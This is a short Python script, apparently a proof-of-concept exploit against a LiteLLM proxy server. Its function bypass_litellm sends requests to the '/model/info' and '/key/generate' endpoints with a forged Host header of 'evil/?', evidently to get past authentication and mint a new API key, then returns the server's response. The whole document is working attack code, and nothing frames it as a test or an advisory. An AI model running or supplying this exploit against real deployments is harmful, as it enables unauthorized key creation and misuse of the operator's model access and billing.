import urllib.request

def bypass_litellm(base_url):
    req1 = urllib.request.Request(base_url + "/model/info", headers={"Host": "evil/?"})
    urllib.request.urlopen(req1)
    req2 = urllib.request.Request(base_url + "/key/generate", data=b"{}", headers={"Host": "evil/?"})
    return urllib.request.urlopen(req2).read()
